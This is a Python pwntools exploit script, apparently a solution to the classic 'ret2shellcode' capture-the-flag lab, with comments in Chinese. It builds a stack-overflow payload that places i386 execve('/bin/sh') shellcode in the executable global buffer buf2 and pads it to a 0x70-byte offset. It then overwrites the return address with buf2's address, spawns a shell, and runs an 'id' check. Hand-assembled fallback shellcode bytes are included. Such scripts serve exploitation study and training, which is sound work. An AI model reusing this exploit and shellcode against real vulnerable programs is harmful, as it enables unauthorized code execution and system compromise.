#!/usr/bin/env python3
"""ret2shellcode：把 shellcode 写进可执行的全局缓冲区 buf2，并覆盖返回地址跳过去执行。"""
import os
from pwn import *

context.update(arch='i386', os='linux', log_level='info')

BIN = './ret2shellcode'
RUNNER = os.environ.get('RUN32')
OFFSET = 0x70

# 用途：当前环境若缺少 cpp（shellcraft 的外部依赖），效果与 shellcraft 等价
FALLBACK_SC = (b"\x31\xc0"                # xor  eax, eax
               b"\x50"                    # push eax
               b"\x68\x2f\x2f\x73\x68"    # push "//sh"
               b"\x68\x2f\x62\x69\x6e"    # push "/bin"
               b"\x89\xe3"                # mov  ebx, esp
               b"\x50\x53"                # push eax / push ebx
               b"\x89\xe1"                # mov  ecx, esp
               b"\x31\xd2"                # xor  edx, edx
               b"\xb0\x0b"                # mov  al, 11 (execve)
               b"\xcd\x80")               # int  0x80

elf = ELF(BIN, checksec=False)
buf2 = elf.symbols['buf2']

try:
    sc = asm(shellcraft.i386.sh())        # 优先用 shellcraft（依赖系统里的 cpp）
except Exception as e:                     # 缺 cpp 时不再崩溃，改用内置字节
    log.warning('shellcraft 不可用（%s），改用内置 shellcode' % type(e).__name__)
    sc = FALLBACK_SC
print('shellcode length: %d' % len(sc))

payload = sc.ljust(OFFSET, b'A') + p32(buf2)

argv = ([RUNNER] if RUNNER else []) + [BIN]
p = process(argv)
p.recvuntil(b'this time !!!')
p.sendline(payload)
if os.environ.get('VERIFY'):
    p.sendline(b'echo PWNED_ret2shellcode; id; exit')
    print(p.recvall(timeout=3).decode(errors='replace'))
else:
    p.interactive()
